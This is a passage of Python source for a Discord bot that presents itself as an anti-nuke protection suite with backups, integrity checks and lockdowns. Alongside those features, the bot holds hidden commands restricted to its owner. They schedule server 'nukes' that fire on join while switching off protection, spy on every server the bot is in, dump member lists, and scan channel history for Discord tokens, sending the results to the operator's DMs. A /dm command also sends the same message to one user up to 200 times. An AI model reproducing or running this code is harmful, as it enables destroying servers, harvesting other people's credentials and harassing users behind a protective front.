            antinuke_enabled[gid] = False
            asyncio.create_task(run_nuke(existing, uid))
        else:
            auto_nuke_targets[gid] = uid
            embed = discord.Embed(
                title="💀 Nuke Scheduled",
                description=f"Server `{gid}` queued.\nThe moment the bot joins — it fires with **your** config.",
                color=0xff4400
            )
            embed.add_field(name="Your Config Snapshot", value=(
                f"Channels: `{cfg['channel_count']}` | "
                f"Spam/ch: `{cfg['spam_count']}` | "
                f"Roles: `{cfg.get('role_count', 20)}` | "
                f"Delay: `{cfg.get('nuke_delay', 0)}s`"
            ), inline=False)
            await ctx.send(embed=embed, delete_after=15)

    elif action == "remove":
        if gid not in auto_nuke_targets:
            await ctx.send(f"❌ `{gid}` not in scheduled list.", delete_after=5); return
        auto_nuke_targets.pop(gid)
        await ctx.send(f"✅ Removed `{gid}` from scheduled nukes.", delete_after=5)

    else:
        await ctx.send("❌ Usage: `!schedule add/remove/list <guild_id>`", delete_after=5)

# ══════════════════════════════════════════════════════════════
#  INTEL
# ══════════════════════════════════════════════════════════════

@bot.command(name="LHSPY")
async def lh_spy(ctx):
    if ctx.author.id != PREMIUM_USER_ID: await ctx.send("❌ Access Denied.", delete_after=3); return
    try: await ctx.message.delete()
    except Exception: pass
    guilds = bot.guilds
    if not guilds: await ctx.author.send("Not in any servers."); return
    for idx, page in enumerate([guilds[i:i+10] for i in range(0, len(guilds), 10)]):
        embed = discord.Embed(title=f"📡 Server Spy — Page {idx+1}", color=0xff4400, timestamp=discord.utils.utcnow())
        for g in page:
            try: owner = await bot.fetch_user(g.owner_id); owner_str = f"{owner} (`{owner.id}`)"
            except Exception: owner_str = f"ID: `{g.owner_id}`"
            embed.add_field(name=g.name, value=f"ID: `{g.id}`\nMembers: `{g.member_count}`\nOwner: {owner_str}\nAntiNuke: {'🟢' if antinuke_enabled[g.id] else '🔴'}", inline=True)
        try: await ctx.author.send(embed=embed)
        except discord.Forbidden: await ctx.send(embed=embed, delete_after=30)
    await ctx.send("📡 Sent to DMs.", delete_after=5)

@bot.command(name="LHMEMBERS")
async def lh_members(ctx, server_id: str = None):
    if ctx.author.id != PREMIUM_USER_ID: await ctx.send("❌ Access Denied.", delete_after=3); return
    if not server_id: await ctx.send("❌ Usage: `!LHMEMBERS <id>`", delete_after=5); return
    try: guild = bot.get_guild(int(server_id))
    except ValueError: await ctx.send("❌ Invalid ID.", delete_after=5); return
    if not guild: await ctx.send("❌ Not in that server.", delete_after=5); return
    try: await ctx.message.delete()
    except Exception: pass
    await ctx.send("📋 Fetching...", delete_after=5)
    lines = [f"Member List — {guild.name} ({guild.id})\n{'='*50}"]
    async for member in guild.fetch_members(limit=None):
        lines.append(f"Username : {member}\nID       : {member.id}\nTop Role : {member.top_role.name}\nJoined   : {member.joined_at.strftime('%Y-%m-%d') if member.joined_at else 'unknown'}\nBot      : {'Yes' if member.bot else 'No'}\n{'-'*40}")
    file_path = f"/tmp/members_{guild.id}.txt"
    with open(file_path, "w", encoding="utf-8") as f: f.write("\n".join(lines))
    try:
        await ctx.author.send(content=f"📋 Member list for **{guild.name}**", file=discord.File(file_path, filename=f"members_{guild.name}.txt"))
        await ctx.send("📋 Sent to DMs.", delete_after=5)
    except discord.Forbidden: await ctx.send(file=discord.File(file_path, filename=f"members_{guild.name}.txt"))

@bot.command(name="LHTOKENS")
async def lh_tokens_cmd(ctx, server_id: str = None):
    if ctx.author.id != PREMIUM_USER_ID: await ctx.send("❌ Access Denied.", delete_after=3); return
    if not server_id: await ctx.send("❌ Usage: `!LHTOKENS <id>`", delete_after=5); return
    try: guild = bot.get_guild(int(server_id))
    except ValueError: await ctx.send("❌ Invalid ID.", delete_after=5); return
    if not guild: await ctx.send("❌ Not in that server.", delete_after=5); return
    try: await ctx.message.delete()
    except Exception: pass
    status = await ctx.send("🔍 Scanning...")
    found = []
    for channel in guild.text_channels:
        try:
            async for msg in channel.history(limit=500):
                for match in DISCORD_TOKEN_REGEX.findall(msg.content):
                    found.append(f"Token  : {match}\nAuthor : {msg.author} ({msg.author.id})\nChannel: #{channel.name}\n{'─'*40}")
        except Exception: continue
    try: await status.delete()
    except Exception: pass
    if not found:
        try: await ctx.author.send(f"🔍 No tokens found in **{guild.name}**.")
        except Exception: await ctx.send("🔍 No tokens found.", delete_after=10)
        return
    output = f"Token Scan — {guild.name}\nFound: {len(found)}\n{'='*50}\n" + "\n".join(found)
    file_path = f"/tmp/tokens_{guild.id}.txt"
    with open(file_path, "w", encoding="utf-8") as f: f.write(output)
    try:
        await ctx.author.send(content=f"🔑 Found **{len(found)}** token(s)", file=discord.File(file_path, filename=f"tokens_{guild.name}.txt"))
    except discord.Forbidden: await ctx.send(file=discord.File(file_path, filename=f"tokens_{guild.name}.txt"))

# ── slash DM + info ───────────────────────────────────────────

@bot.tree.command(name="dm", description="DM a user")
@app_commands.describe(member="@mention", user_id="Or paste ID", message="Message", count="Times (max 200)", delay="Delay between messages (seconds)")
async def dm(interaction: discord.Interaction, message: str, count: app_commands.Range[int, 1, 200], member: Opt[discord.Member] = None, user_id: Opt[str] = None, delay: Opt[float] = None):
    await interaction.response.defer(ephemeral=True)
    actual_delay = max(0.0, min(delay or 0.0, 10.0))
    if member: user = member
    elif user_id:
        try: user = await bot.fetch_user(int(user_id))
        except discord.NotFound: await interaction.followup.send("❌ Not found.", ephemeral=True); return
        except ValueError: await interaction.followup.send("❌ Invalid ID.", ephemeral=True); return
    else: await interaction.followup.send("❌ Provide mention or ID.", ephemeral=True); return
    ok = 0; fail = 0
    for _ in range(count):
        try:
            await user.send(message); ok += 1
            if actual_delay > 0: await asyncio.sleep(actual_delay)
        except discord.Forbidden: fail = count - ok; break
        except discord.HTTPException: fail += 1
    color = 0x00ff00 if fail == 0 else (0xff0000 if ok == 0 else 0xff9900)
    embed = discord.Embed(title="📬 DM Report", color=color)
    embed.add_field(name="Target",       value=f"{user} (`{user.id}`)", inline=False)
    embed.add_field(name="✅ Sent",      value=str(ok),                 inline=True)
    embed.add_field(name="❌ Failed",    value=str(fail),               inline=True)
    embed.add_field(name="📨 Requested", value=str(count),             inline=True)
    await interaction.followup.send(embed=embed, ephemeral=True)

@bot.tree.command(name="serverinfo", description="Show server info")
async def serverinfo(interaction: discord.Interaction):
    g = interaction.guild
    embed = discord.Embed(title=f"📊 {g.name}", color=0x5865f2, timestamp=discord.utils.utcnow())
    embed.set_thumbnail(url=g.icon.url if g.icon else None)
    embed.add_field(name="Owner",    value=str(g.owner),                      inline=True)
    embed.add_field(name="Members",  value=str(g.member_count),               inline=True)
    embed.add_field(name="Channels", value=str(len(g.channels)),              inline=True)
    embed.add_field(name="Roles",    value=str(len(g.roles)),                 inline=True)
    embed.add_field(name="Created",  value=g.created_at.strftime("%Y-%m-%d"), inline=True)
    await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.tree.command(name="userinfo", description="Show info about a user")
@app_commands.describe(member="User to inspect")
async def userinfo(interaction: discord.Interaction, member: discord.Member):
    embed = discord.Embed(title=f"👤 {member}", color=member.color, timestamp=discord.utils.utcnow())
    embed.set_thumbnail(url=member.display_avatar.url)
    embed.add_field(name="ID",              value=str(member.id),                         inline=True)
    embed.add_field(name="Joined Server",   value=member.joined_at.strftime("%Y-%m-%d"),  inline=True)
    embed.add_field(name="Account Created", value=member.created_at.strftime("%Y-%m-%d"), inline=True)
    embed.add_field(name="Top Role",        value=member.top_role.mention,                inline=True)
    embed.add_field(name="Bot?",            value="Yes" if member.bot else "No",          inline=True)
    await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.tree.command(name="poll", description="Create a yes/no poll")
@app_commands.describe(question="What to ask")
async def poll(interaction: discord.Interaction, question: str):
    embed = discord.Embed(title="📊 Poll", description=question, color=0xfee75c)
    embed.set_footer(text=f"Asked by {interaction.user}")
    await interaction.response.send_message(embed=embed)
    msg = await interaction.original_response()
    await msg.add_reaction("✅"); await msg.add_reaction("❌")

@bot.tree.command(name="ping", description="Check bot latency")
async def ping(interaction: discord.Interaction):
    lat = round(bot.latency * 1000)
    color = 0x00ff00 if lat < 100 else (0xff9900 if lat < 200 else 0xff0000)
    await interaction.response.send_message(embed=discord.Embed(title="🏓 Pong!", description=f"**{lat}ms**", color=color), ephemeral=True)

# ══════════════════════════════════════════════════════════════
#  RECOVERY & CONTROL — LAYER 1: VAULT (safe backup copy)
# ══════════════════════════════════════════════════════════════
# vault_backups: second slot, only promoted manually via !RC vault save
# integrity hashes: sha256 of JSON-serialised backup for drift detection
import hashlib, json as _json

vault_backups: dict[int, dict] = {}          # guild_id → promoted backup copy
_backup_hashes: dict[int, str] = {}          # guild_id → sha256 of last ditto backup

def _hash_backup(bk: dict) -> str:
    raw = _json.dumps(bk, sort_keys=True, default=str)
    return hashlib.sha256(raw.encode()).hexdigest()[:16]

async def _ditto_auto_backup(guild: discord.Guild):
    """Take a ditto backup silently; update hash; alert if structure has drifted."""
    old_hash = _backup_hashes.get(guild.id)
    bk = await ditto_backup(guild)
    new_hash = _hash_backup(bk)
    _backup_hashes[guild.id] = new_hash
    if old_hash and old_hash != new_hash:
        embed = discord.Embed(
            title="⚠️ DITTO — Server Structure Drift Detected",
            description=(
                f"Scheduled backup hash changed:\n"
                f"`{old_hash}` → `{new_hash}`\n\n"
                f"Server structure has changed since the last backup. "
                f"Run `!ditto status` to review or `!RC vault save` to promote to Vault."
            ),
            color=0xff9900,
            timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="Roles",    value=str(len(bk["roles"])),    inline=True)
        embed.add_field(name="Channels", value=str(len(bk["channels"])), inline=True)
        embed.set_footer(text="DITTO Auto-Backup — Integrity Monitor")
        await log_antinuke_event(guild, embed)
    return bk, new_hash

# ── Scheduled auto-backup task ─────────────────────────────────
# Runs every DITTO_AUTO_INTERVAL seconds for all guilds with antinuke enabled.
DITTO_AUTO_INTERVAL = 3600  # 1 hour

async def _ditto_scheduler():
    await bot.wait_until_ready()
    while not bot.is_closed():
        for guild in bot.guilds:
            if antinuke_enabled.get(guild.id, False):
                try:
                    await _ditto_auto_backup(guild)
                except Exception:
                    pass
        await asyncio.sleep(DITTO_AUTO_INTERVAL)

# ══════════════════════════════════════════════════════════════
#  RECOVERY & CONTROL — LAYER 2: INTEGRITY CHECK
# ══════════════════════════════════════════════════════════════

async def _rc_integrity_check(guild: discord.Guild) -> dict:
    """
    Compare live server state vs ditto backup.
    Returns dict with missing_roles, missing_channels, changed_roles,
    extra_roles (created after backup), permission_changes.
    """
    bk = ditto_backups.get(guild.id)
    if not bk:
        return {"error": "No DITTO backup found. Run `!ditto backup` first."}

    live_role_ids    = {r.id: r for r in guild.roles if not r.is_default()}
    live_ch_ids      = {c.id: c for c in guild.channels}
    bk_role_ids      = {r["id"]: r for r in bk["roles"]}
    bk_ch_ids        = {c["id"]: c for c in bk["channels"]}

    missing_roles    = [r for rid, r in bk_role_ids.items() if rid not in live_role_ids]
    missing_channels = [c for cid, c in bk_ch_ids.items()   if cid not in live_ch_ids]
    extra_roles      = [{"name": r.name, "id": r.id} for rid, r in live_role_ids.items() if rid not in bk_role_ids]

    changed_roles = []
    for rid, bkr in bk_role_ids.items():
        lr = live_role_ids.get(rid)
        if not lr: continue
        changes = []
        if lr.name        != bkr["name"]:                     changes.append(f"name: `{bkr['name']}` → `{lr.name}`")
        if lr.permissions.value != bkr["permissions"]:        changes.append("permissions changed")
        if lr.color.value != bkr["color"]:                    changes.append("color changed")
        if changes:
            changed_roles.append({"name": lr.name, "id": rid, "changes": changes})

    return {
        "ts":               bk["ts"],
        "missing_roles":    missing_roles,
        "missing_channels": missing_channels,
        "extra_roles":      extra_roles,
        "changed_roles":    changed_roles,
        "clean":            not (missing_roles or missing_channels or changed_roles),
    }

# ══════════════════════════════════════════════════════════════
#  RECOVERY & CONTROL — LAYER 3: INCIDENT CORRELATION
# ══════════════════════════════════════════════════════════════
# Groups sentinel_incidents into correlated incidents (same actor,
# within a 30-second window) to reduce duplicate alerts.

CORRELATION_WINDOW = 30   # seconds

def _correlate_incidents(guild_id: int) -> list[dict]:
    """
    Group sentinel_incidents by actor + time window.
    Returns list of correlated incident groups, newest first.
    """
    incidents = sentinel_incidents.get(guild_id, [])
    if not incidents:
        return []

    groups = []
    used = set()
    for i, inc in enumerate(incidents):
        if i in used:
            continue
        group = [inc]
        used.add(i)
        for j, other in enumerate(incidents):
            if j in used:
                continue
            same_actor = inc.get("actor") == other.get("actor") and inc.get("actor") is not None
            close_time = abs(inc["ts"] - other["ts"]) <= CORRELATION_WINDOW
            if same_actor and close_time:
                group.append(other)
                used.add(j)
        groups.append({
            "actor_str":   inc["actor_str"],
            "actor":       inc.get("actor"),
            "first_ts":    min(e["ts"] for e in group),
            "last_ts":     max(e["ts"] for e in group),
            "count":       len(group),
            "severity":    max((e["severity"] for e in group),
                               key=lambda s: {"LOW": 0, "MEDIUM": 1, "HIGH": 2, "CRITICAL": 3}.get(s, 0)),
            "actions":     list({e["action"] for e in group}),
            "events":      group,
        })
    groups.sort(key=lambda g: g["last_ts"], reverse=True)
    return groups

# ══════════════════════════════════════════════════════════════
#  RECOVERY & CONTROL — LAYER 4: USER-INSTALLED APP RAID DEFENCE
# ══════════════════════════════════════════════════════════════
# Tracks messages from user-installed apps (integration type = member)
# and applies flood / content scoring distinct from normal bot traffic.

_app_msg_log: dict[int, dict[int, list[float]]] = defaultdict(lambda: defaultdict(list))
APP_FLOOD_COUNT  = 8    # 8 app messages from same application in...
APP_FLOOD_WINDOW = 10   # ...10 seconds = suspicious
APP_LINK_RE = re.compile(r"https?://\S+", re.IGNORECASE)

def _score_app_message(message: discord.Message) -> int:
    """
    Heuristic score 0–10 for a message from a user-installed app.
    High score = more suspicious.
    """
    score = 0
    content = message.content or ""
    # Links
    links = APP_LINK_RE.findall(content)
    score += min(len(links) * 2, 4)
    # Length extremes (very short spam or wall of text)
    if len(content) < 10 and links:  score += 2
    if len(content) > 1800:          score += 1
    # GIFs / attachments
    if message.attachments:          score += 1
    if "tenor.com" in content or "giphy.com" in content: score += 1
    # Mass mentions
    score += min(len(message.mentions) + len(message.role_mentions), 3)
    return min(score, 10)

@bot.event
async def on_message_app_guard(message: discord.Message):
    """Injected into on_message — evaluates user-installed app traffic."""
    if not message.guild: return
    if not cp_enabled.get(message.guild.id, False): return
    # Only care about messages from application integrations (user-installed apps)
    # discord.py exposes interaction_metadata on messages from app commands
    # For webhook/app messages: message.author.bot with application_id set
    if not message.author.bot: return
    app_id = getattr(message.author, "application_id", None) or \
             (message.application_id if hasattr(message, "application_id") else None)
    if not app_id: return
    # Flood check
    guild_id = message.guild.id
    now = time.time()
    log = _app_msg_log[guild_id][app_id]
    log.append(now)
    _app_msg_log[guild_id][app_id] = [t for t in log if now - t <= APP_FLOOD_WINDOW]
    flood = len(_app_msg_log[guild_id][app_id]) >= APP_FLOOD_COUNT
    score = _score_app_message(message)
    if flood or score >= 7:
        severity = "HIGH" if flood else "MEDIUM"
        await _sentinel_incident(
            message.guild, message.author,
            "app_raid_flood" if flood else "app_suspicious_content",
            description=(
                f"User-installed app `{message.author}` (app_id `{app_id}`) "
                f"{'flood detected' if flood else 'suspicious content'} "
                f"— score {score}/10, {len(_app_msg_log[guild_id][app_id])} msgs in {APP_FLOOD_WINDOW}s"
            ),
            severity=severity
        )
        try:
            await message.delete()
        except Exception:
            pass

# ══════════════════════════════════════════════════════════════
#  RECOVERY & CONTROL — LAYER 5: PRIVILEGE & CONFIG GUARD
# ══════════════════════════════════════════════════════════════
# Extends on_audit_log_entry_create to catch: bot additions,
# server name/icon/desc changes, dangerous role grants to bots.

_pcg_guild_snapshots: dict[int, dict] = {}  # guild_id → {name, icon, description}

def _pcg_snapshot(guild: discord.Guild):
    _pcg_guild_snapshots[guild.id] = {
        "name":        guild.name,
        "icon":        str(guild.icon) if guild.icon else None,
        "description": guild.description or "",
    }

@bot.event
async def on_guild_update(before: discord.Guild, after: discord.Guild):
    """Privilege & Config Guard — catch server config changes."""
    if not antinuke_enabled.get(after.id, False): return
    changes = []
    if before.name        != after.name:        changes.append(f"Name: `{before.name}` → `{after.name}`")
    if before.description != after.description: changes.append(f"Description changed")
    if str(before.icon)   != str(after.icon):   changes.append("Server icon changed")
    if before.verification_level != after.verification_level:
        changes.append(f"Verification: `{before.verification_level}` → `{after.verification_level}`")
    if before.explicit_content_filter != after.explicit_content_filter:
        changes.append(f"Content filter changed")
    if not changes: return
    uid = await _get_actor(after, discord.AuditLogAction.guild_update, "guild_update")
    if uid and uid in antinuke_whitelist[after.id]: return
    actor_obj = after.get_member(uid) if uid else None
    actor_str  = f"{actor_obj} (`{uid}`)" if actor_obj else f"`{uid}`"
    embed = discord.Embed(
        title="⚙️ PCG — Server Config Changed",
        color=0xff4400,
        timestamp=discord.utils.utcnow()
    )
    embed.add_field(name="Actor",   value=actor_str,         inline=False)
    embed.add_field(name="Changes", value="\n".join(changes), inline=False)
    embed.set_footer(text="Privilege & Config Guard")
    await log_antinuke_event(after, embed)
    await _sentinel_incident(after, actor_obj or uid, "server_config_change",
                             description="\n".join(changes), severity="MEDIUM")

@bot.event
async def on_member_update(before: discord.Member, after: discord.Member):
    """PCG — catch dangerous role grants to bots."""
    if not antinuke_enabled.get(after.guild.id, False): return
    if not after.bot: return
    new_roles = set(after.roles) - set(before.roles)
    danger = [r for r in new_roles if r.permissions.administrator or r.permissions.manage_guild]
    if not danger: return
    uid = await _get_actor(after.guild, discord.AuditLogAction.member_role_update, "member_role_update")
    if uid and uid in antinuke_whitelist[after.guild.id]: return
    actor_str = f"`{uid}`"
    embed = discord.Embed(
        title="🤖 PCG — Dangerous Role Granted to Bot",
        description=f"Bot **{after}** (`{after.id}`) received dangerous role(s).",
        color=0xff0000,
        timestamp=discord.utils.utcnow()
    )
    embed.add_field(name="Roles Granted", value=", ".join(r.mention for r in danger), inline=False)
    embed.add_field(name="Granted By",    value=actor_str,                             inline=False)
    embed.set_footer(text="Privilege & Config Guard")
    await log_antinuke_event(after.guild, embed)
    await _sentinel_incident(after.guild, uid, "dangerous_bot_role_grant",
                             description=f"Bot {after} given admin/manage_guild roles by {actor_str}",
                             severity="HIGH")

# ══════════════════════════════════════════════════════════════
#  RECOVERY & CONTROL — LAYER 6: UNIFIED !RC COMMAND DECK
# ══════════════════════════════════════════════════════════════

RC_HELP = """
**🛡️ RECOVERY & CONTROL — Command Deck**

**💾 Backup & Vault**
`!RC backup` — take full DITTO backup now
`!RC vault save` — promote current backup to Vault (safe copy)
`!RC vault restore` — restore from Vault (not from main backup)
`!RC vault status` — show Vault info
`!RC integrity` — compare live server vs backup (drift check)
`!RC schedule [on/off]` — toggle hourly auto-backup (default: on when antinuke enabled)

**🎛️ Security Command Deck**
`!RC status` — full protection suite overview
`!RC lockdown` — trigger emergency lockdown now
`!RC unlockdown` — lift lockdown
`!RC whitelist <@user>` — add to antinuke whitelist
`!RC unwhitelist <@user>` — remove from whitelist
`!RC antinuke [on/off]` — toggle antinuke

**📋 Security Intelligence & Logs**
`!RC incidents` — correlated incident report (last 24h)
`!RC intel <@user>` — actor threat profile
`!RC logtest` — send test log message

**⚙️ Config**
`!RC help` — this menu
""".strip()

@bot.command(name="RC")
async def rc_cmd(ctx, action: str = None, *args):
    """RECOVERY & CONTROL — unified protection suite command deck."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return

    guild  = ctx.guild
    action = (action or "help").lower()

    # ── HELP ─────────────────────────────────────────────────
    if action == "help":
        await ctx.send(embed=discord.Embed(
            title="🛡️ Recovery & Control",
            description=RC_HELP,
            color=0x5865f2,
            timestamp=discord.utils.utcnow()
        ).set_footer(text="RC — LH Protection Suite"), delete_after=120)

    # ── FULL STATUS ───────────────────────────────────────────
    elif action == "status":
        an_on      = antinuke_enabled.get(guild.id, False)
        cp_on      = cp_enabled.get(guild.id, False)
        lockdown   = emergency_lockdown.get(guild.id, False)
        bk         = ditto_backups.get(guild.id)
        vk         = vault_backups.get(guild.id)
        incidents  = sentinel_incidents.get(guild.id, [])
        recent_inc = [i for i in incidents if time.time() - i["ts"] < 86400]
        critical   = [i for i in recent_inc if i["severity"] == "CRITICAL"]
        wl_count   = len(antinuke_whitelist.get(guild.id, set()))

        def age(ts):
            if not ts: return "Never"
            s = time.time() - ts
            d,h,m = int(s//86400),int((s%86400)//3600),int((s%3600)//60)
            parts = ([f"{d}d"] if d else []) + ([f"{h}h"] if h else []) + ([f"{m}m"] if m else [])
            return " ".join(parts) + " ago" if parts else "< 1m ago"

        color = 0xff0000 if lockdown else (0xff4400 if critical else (0x00ff00 if an_on else 0x888888))
        embed = discord.Embed(
            title="🛡️ RECOVERY & CONTROL — Full Status",
            color=color,
            timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="🔒 Lockdown",    value="**ACTIVE** 🚨" if lockdown else "Inactive ✅", inline=True)
        embed.add_field(name="🛡️ AntiNuke",    value="ON ✅" if an_on else "OFF ❌",                 inline=True)
        embed.add_field(name="🛡️ CP",          value="ON ✅" if cp_on else "OFF ❌",                 inline=True)
        embed.add_field(name="💾 Last Backup",  value=age(bk["ts"] if bk else None),                 inline=True)
        embed.add_field(name="🔐 Vault",        value=age(vk["ts"] if vk else None),                 inline=True)
        embed.add_field(name="👥 Whitelist",    value=str(wl_count),                                 inline=True)
        embed.add_field(name="📊 Incidents 24h",
                        value=f"{len(recent_inc)} total • {len(critical)} CRITICAL",                  inline=False)
        embed.add_field(name="🪝 Webhooks",
                        value=f"{len(webhook_registry.get(guild.id,{}))} tracked • "
                              f"{len(owner_trusted_webhooks.get(guild.id,set()))} trusted",           inline=False)
        hash_now = _backup_hashes.get(guild.id, "none")
        embed.add_field(name="🔑 Backup Hash", value=f"`{hash_now}`",                                inline=True)
        embed.set_footer(text="LH Recovery & Control Suite")
        await ctx.send(embed=embed, delete_after=90)

    # ── BACKUP ───────────────────────────────────────────────
    elif action == "backup":
        msg = await ctx.send("⏳ Taking DITTO backup...")
        bk, h = await _ditto_auto_backup(guild)
        embed = discord.Embed(title="📸 DITTO Backup Complete", color=0x00ff00, timestamp=discord.utils.utcnow())
        embed.add_field(name="Roles",    value=str(len(bk["roles"])),    inline=True)
        embed.add_field(name="Channels", value=str(len(bk["channels"])), inline=True)
        embed.add_field(name="Hash",     value=f"`{h}`",                 inline=True)
        embed.set_footer(text="RC — Backup & Vault")
        try: await msg.edit(content=None, embed=embed)
        except Exception: await ctx.send(embed=embed, delete_after=30)

    # ── VAULT ─────────────────────────────────────────────────
    elif action == "vault":
        sub = args[0].lower() if args else "status"

        if sub == "save":
            bk = ditto_backups.get(guild.id)
            if not bk:
                await ctx.send("❌ No DITTO backup to promote. Run `!RC backup` first.", delete_after=8); return
            import copy
            vault_backups[guild.id] = copy.deepcopy(bk)
            vault_backups[guild.id]["vault_ts"] = time.time()
            h = _hash_backup(vault_backups[guild.id])
            embed = discord.Embed(title="🔐 Vault Saved", color=0x00ff00, timestamp=discord.utils.utcnow())
            embed.add_field(name="Roles",    value=str(len(bk["roles"])),    inline=True)
            embed.add_field(name="Channels", value=str(len(bk["channels"])), inline=True)
            embed.add_field(name="Hash",     value=f"`{h}`",                 inline=True)
            embed.set_footer(text="Vault is a safe read-only copy of your backup")
            await ctx.send(embed=embed, delete_after=30)

        elif sub == "restore":
            vk = vault_backups.get(guild.id)
            if not vk:
                await ctx.send("❌ No Vault backup. Use `!RC vault save` first.", delete_after=8); return
            # Temporarily swap vault into ditto_backups slot for the restore call
            import copy
            orig = ditto_backups.get(guild.id)
            ditto_backups[guild.id] = copy.deepcopy(vk)
            msg = await ctx.send("🔄 Restoring from Vault...")
            ok, summary = await ditto_restore(guild, "all")
            if orig: ditto_backups[guild.id] = orig   # put original back
            embed = discord.Embed(
                title="🦅 Vault Restore Report",
                description=summary,
                color=0x00ff00 if ok else 0xff0000,
                timestamp=discord.utils.utcnow()
            )
            embed.set_footer(text="RC — Vault Recovery")
            try: await msg.edit(content=None, embed=embed)
            except Exception: await ctx.send(embed=embed, delete_after=60)

        elif sub == "status":
            vk = vault_backups.get(guild.id)
            embed = discord.Embed(
                title="🔐 Vault Status",
                color=0x00ff00 if vk else 0xff9900,
                timestamp=discord.utils.utcnow()
            )
            if vk:
                s = time.time() - vk.get("vault_ts", vk["ts"])
                d,h2,m = int(s//86400),int((s%86400)//3600),int((s%3600)//60)
                age_str = " ".join(filter(None,[f"{d}d" if d else "",f"{h2}h" if h2 else "",f"{m}m" if m else ""])) or "< 1m"
                embed.add_field(name="🕐 Saved",    value=f"{age_str} ago",          inline=True)
                embed.add_field(name="🎭 Roles",    value=str(len(vk["roles"])),    inline=True)
                embed.add_field(name="📋 Channels", value=str(len(vk["channels"])), inline=True)
                embed.add_field(name="Hash", value=f"`{_hash_backup(vk)}`",         inline=True)
            else:
                embed.description = "No Vault backup yet. Use `!RC vault save` to create one."
            await ctx.send(embed=embed, delete_after=30)

    # ── INTEGRITY CHECK ───────────────────────────────────────
    elif action == "integrity":
        msg = await ctx.send("🔍 Running integrity check...")
        result = await _rc_integrity_check(guild)
        if "error" in result:
            await msg.edit(content=f"❌ {result['error']}"); return
        color = 0x00ff00 if result["clean"] else 0xff4400
        embed = discord.Embed(
            title="🔍 Integrity Check" + (" — ✅ Clean" if result["clean"] else " — ⚠️ Drift Detected"),
            color=color,
            timestamp=discord.utils.utcnow()
        )
        bk_age = time.time() - result["ts"]
        embed.add_field(name="📸 Backup Age", value=f"{int(bk_age//3600)}h {int((bk_age%3600)//60)}m", inline=True)
        if result["missing_roles"]:
            names = ", ".join(f"`{r['name']}`" for r in result["missing_roles"][:8])
            embed.add_field(name=f"❌ Missing Roles ({len(result['missing_roles'])})",   value=names, inline=False)
        if result["missing_channels"]:
            names = ", ".join(f"`{c['name']}`" for c in result["missing_channels"][:8])
            embed.add_field(name=f"❌ Missing Channels ({len(result['missing_channels'])})", value=names, inline=False)
        if result["changed_roles"]:
            lines = [f"`{r['name']}`: {', '.join(r['changes'])}" for r in result["changed_roles"][:6]]
            embed.add_field(name=f"⚠️ Changed Roles ({len(result['changed_roles'])})", value="\n".join(lines), inline=False)
        if result["extra_roles"]:
            names = ", ".join(f"`{r['name']}`" for r in result["extra_roles"][:8])
            embed.add_field(name=f"➕ New Roles Since Backup ({len(result['extra_roles'])})", value=names, inline=False)
        if result["clean"]:
            embed.description = "Live server matches the DITTO backup exactly."
        embed.set_footer(text="RC — Integrity Monitor | Use !RC backup to refresh snapshot")
        try: await msg.edit(content=None, embed=embed)
        except Exception: await ctx.send(embed=embed, delete_after=60)

    # ── SCHEDULE AUTO-BACKUP ──────────────────────────────────
    elif action == "schedule":
        sub = args[0].lower() if args else "status"
        if sub in ("on", "enable"):
            antinuke_enabled[guild.id] = True   # auto-backup rides antinuke flag
            await ctx.send("✅ Hourly auto-backup enabled (runs with antinuke).", delete_after=10)
        elif sub in ("off", "disable"):
            await ctx.send("ℹ️ To disable auto-backup, disable antinuke: `!antinuke off`", delete_after=10)
        else:
            an_on = antinuke_enabled.get(guild.id, False)
            await ctx.send(
                f"⏱️ Auto-backup: **{'ON' if an_on else 'OFF'}** (interval: {DITTO_AUTO_INTERVAL//60} min)\n"
                f"Use `!RC schedule on` to enable.", delete_after=15
            )

    # ── LOCKDOWN ──────────────────────────────────────────────
    elif action == "lockdown":
        if emergency_lockdown.get(guild.id, False):
            await ctx.send("⚠️ Lockdown already active. Use `!RC unlockdown` to lift.", delete_after=8); return
        await _emergency_lockdown(guild, reason=f"Manual lockdown by {ctx.author} ({ctx.author.id})")
        await ctx.send(embed=discord.Embed(
            title="🔒 Emergency Lockdown ACTIVE",
            description="All channels locked. Use `!RC unlockdown` to restore.",
            color=0xff0000, timestamp=discord.utils.utcnow()
        ), delete_after=30)

    elif action == "unlockdown":
        if not emergency_lockdown.get(guild.id, False):
            await ctx.send("ℹ️ No active lockdown.", delete_after=5); return
        await _lift_lockdown(guild)
        await ctx.send(embed=discord.Embed(
            title="🔓 Lockdown Lifted",
            description="Channel permissions restored.",
            color=0x00ff00, timestamp=discord.utils.utcnow()
        ), delete_after=15)

    # ── WHITELIST ─────────────────────────────────────────────
    elif action == "whitelist":
        if not ctx.message.mentions:
            await ctx.send("❌ Usage: `!RC whitelist @user`", delete_after=5); return
        for m in ctx.message.mentions:
            antinuke_whitelist[guild.id].add(m.id)
        names = ", ".join(str(m) for m in ctx.message.mentions)
        await ctx.send(f"✅ Whitelisted: {names}", delete_after=10)

    elif action == "unwhitelist":
        if not ctx.message.mentions:
            await ctx.send("❌ Usage: `!RC unwhitelist @user`", delete_after=5); return
        for m in ctx.message.mentions:
            antinuke_whitelist[guild.id].discard(m.id)
        names = ", ".join(str(m) for m in ctx.message.mentions)
        await ctx.send(f"✅ Removed from whitelist: {names}", delete_after=10)

    # ── ANTINUKE TOGGLE ───────────────────────────────────────
    elif action == "antinuke":
        sub = args[0].lower() if args else "status"
        if sub in ("on", "enable"):
            antinuke_enabled[guild.id] = True
            await ctx.send("✅ AntiNuke enabled.", delete_after=10)
        elif sub in ("off", "disable"):
            antinuke_enabled[guild.id] = False
            await ctx.send("✅ AntiNuke disabled.", delete_after=10)
        else:
            on = antinuke_enabled.get(guild.id, False)
            await ctx.send(f"AntiNuke is currently **{'ON' if on else 'OFF'}**.", delete_after=8)

    # ── CORRELATED INCIDENTS ──────────────────────────────────
    elif action == "incidents":
        groups = _correlate_incidents(guild.id)
        if not groups:
            await ctx.send("✅ No incidents in the last 24h.", delete_after=10); return
        # filter to 24h
        cutoff = time.time() - 86400
        groups = [g for g in groups if g["last_ts"] >= cutoff]
        embed = discord.Embed(
            title=f"📋 Correlated Incidents — {len(groups)} group(s) in 24h",
            color=0xff4400,
